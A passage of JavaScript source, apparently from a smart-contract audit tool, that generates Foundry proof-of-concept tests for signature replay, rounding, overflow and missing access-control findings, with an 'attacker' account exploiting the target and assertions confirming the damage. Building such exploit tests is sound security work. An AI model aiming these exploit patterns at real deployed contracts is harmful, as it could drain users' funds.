      W("vm.prank(attacker);"),
      W(`target.${ident(f.name)}(${callArgs});`),
      W("// The same signature, sent again."),
      W("vm.prank(attacker);"),
      W(`target.${ident(f.name)}(${callArgs});`),
      "",
    );
    const amt = f.ps.find((p) => /^u?int/.test(p.type));
    const credited = amt && new RegExp(`(\\w+)\\s*\\[\\s*msg\\.sender\\s*\\]\\s*\\+=\\s*${esc(amt.name)}\\b`).exec(f.body);
    if (credited && m.uintMaps.has(credited[1])) {
      S.body.push(W(`assertEq(target.${credited[1]}(attacker), 2 * ${values[amt.name]}, "one signature paid out twice");`));
      S.asserts = true;
    } else S.body.push(W("// TODO assert the effect that should only happen once per signature."));
  },

  /* Dividing first throws away the remainder. */
  "division-order"(S, { m, at }) {
    const pat = /\(\s*(\w+)\s*\/\s*([\w.]+)\s*\)\s*\*\s*([\w.]+)/;
    const f = pickFn(m, at, (x) => x.ps.length === 1 && /^u?int/.test(x.ps[0].type) && x.returns.length === 1 && pat.test(x.body) && pat.exec(x.body)[1] === x.ps[0].name);
    if (!f) return;
    const [, , div, mul] = pat.exec(f.body);
    const val = (t) => (/^\d[\d_]*$/.test(t) ? t.replace(/_/g, "") : m.publicVars.has(t) ? `target.${t}()` : null);
    const D = val(div);
    const M = val(mul);
    if (!D || !M) return;
    S.fn = f;
    S.body.push(
      W(`uint256 d = ${D};`),
      W(`uint256 k = ${M};`),
      W("uint256 x = 3 * d - 1; // just under a multiple of the divisor"),
      W("uint256 exact = (x * k) / d;"),
      W(`uint256 got = target.${ident(f.name)}(x);`),
      "",
      W("assertLt(got, exact, \"dividing before multiplying rounds the result down\");"),
    );
    S.asserts = true;
  },

  /* Pre-0.8 arithmetic wraps instead of reverting. */
  overflow(S, { m, at, legacy }) {
    if (!legacy) return;
    const f = pickFn(m, at, (x) => x.ps.some((p) => /^uint/.test(p.type)) && /\[\s*msg\.sender\s*\]\s*-=/.test(x.body));
    if (!f) return;
    S.fn = f;
    const amt = f.ps.find((p) => /^uint/.test(p.type));
    const dec = new RegExp(`(\\w+)\\s*\\[\\s*msg\\.sender\\s*\\]\\s*-=\\s*${esc(amt.name)}\\b`).exec(f.body);
    S.body.push(W("// The attacker holds nothing and takes out 1."), W("vm.prank(attacker);"), W(`target.${ident(f.name)}(${argList(f, (p) => (p === amt ? "1" : null))});`), "");
    if (dec && m.uintMaps.has(dec[1])) {
      S.body.push(W(`assertEq(target.${dec[1]}(attacker), type(uint256).max, "0 - 1 wrapped to the largest balance there is");`));
      S.asserts = true;
    } else S.body.push(W("// TODO assert the value that wrapped around."));
  },

  /* An outsider does what only the owner should. */
  "access-control"(S, { m, at }) {
    const unguarded = (x) => !(x.modifiers || []).length && !/msg\.sender\s*==|==\s*msg\.sender|require\s*\(\s*(owner|admin)|_checkOwner|hasRole/.test(x.body) && !/view|pure/.test(x.mutability || "");
    const privileged = (x) => /^(mint|set|burn|withdraw|sweep|transferOwnership|changeOwner|initialize)/i.test(x.name) && !/view|pure/.test(x.mutability || "");
    const f = at && at.kind === "function" ? at : m.callable.find((x) => unguarded(x) && privileged(x)) || m.callable.find(privileged) || null;
    if (!f) return;
    S.fn = f;
    const ctorFn = m.fns.find((x) => x.kind === "constructor");
    const ownerHolds = Boolean(ctorFn && (/balanceOf\s*\[\s*msg\.sender\s*\]\s*\+?=/.test(ctorFn.body) || /_mint\s*\(\s*msg\.sender/.test(ctorFn.body))) && m.hasBalanceOf;
    const isBurn = /^burn/i.test(f.name);
    const args = argList(f, (p) => (isBurn && ownerHolds && /^address/.test(p.type) ? "owner" : isBurn && /^u?int/.test(p.type) ? "1" : null));
    const send = sendsTo(f.body);
    if (send) S.setup.push(W("vm.deal(address(target), 10 ether);"));
    if (isBurn && ownerHolds) S.body.push(W("uint256 before = target.balanceOf(owner);"));
    if (send) S.body.push(W("uint256 had = attacker.balance;"));
    S.body.push(W("// The attacker is not the deployer, holds no role, and was never approved."), W("vm.prank(attacker);"),
      W(`target.${ident(f.name)}${f.mutability === "payable" ? "{value: 1}" : ""}(${args});`), "");
    const proof = [];
    if (/^mint/i.test(f.name) && m.hasBalanceOf && f.ps.some((p) => /^address/.test(p.type) && placeholder(p.type, p.name).includes("attacker"))) {
      proof.push(W("assertGt(target.balanceOf(attacker), 0, \"an outsider minted to themselves\");"));
    }
    if (isBurn && ownerHolds) proof.push(W("assertLt(target.balanceOf(owner), before, \"an outsider burned someone else's tokens\");"));
    for (const p of f.ps) {
      const set = new RegExp(`\\b(\\w+)\\s*=\\s*${esc(p.name)}\\s*;`).exec(f.body);
      if (!set || !m.publicVars.has(set[1]) || m.constants.has(set[1])) continue;
      const value = placeholder(p.type, p.name);
      if (/TODO|\[\]|""/.test(value)) continue;
      const expect = /^u?int/.test(p.type) ? value.replace(/_/g, "") : value.replace(/^payable\((.*)\)$/, "$1");
      proof.push(W(`assertEq(target.${set[1]}(), ${expect}, "an outsider set ${set[1]}");`));
    }
    if (send && !proof.length) proof.push(W("assertGt(attacker.balance, had, \"an outsider took ether out of the contract\");"));
    if (!proof.length && S.token && sendsToken(f.body)) proof.push(W("assertGt(token.balanceOf(attacker), 0, \"an outsider took tokens out of the contract\");"));
    if (proof.length) { S.body.push(...proof); S.asserts = true; } else S.body.push(W("// TODO assert the privileged effect an outsider must not be able to cause."));
  },

  generic(S, { m, at }) {
    S.body.length = 0;
    S.asserts = false;
    const f = at && at.kind === "function" ? at : null;
    if (f) {
      S.fn = f;
      S.body.push(W("vm.prank(attacker);"), W(`target.${ident(f.name)}${f.mutability === "payable" ? "{value: 1 ether}" : ""}(${argList(f)});`), "",
        W("// TODO assert the state the finding says should be impossible."));
    } else {
      S.body.push(W("// The finding names no function. Read the detail above, pick the entry point"), W("// that reaches it, and call it here as the attacker."), W("vm.prank(attacker);"), W("// TODO target.someFunction(...);"));
    }
  },
};
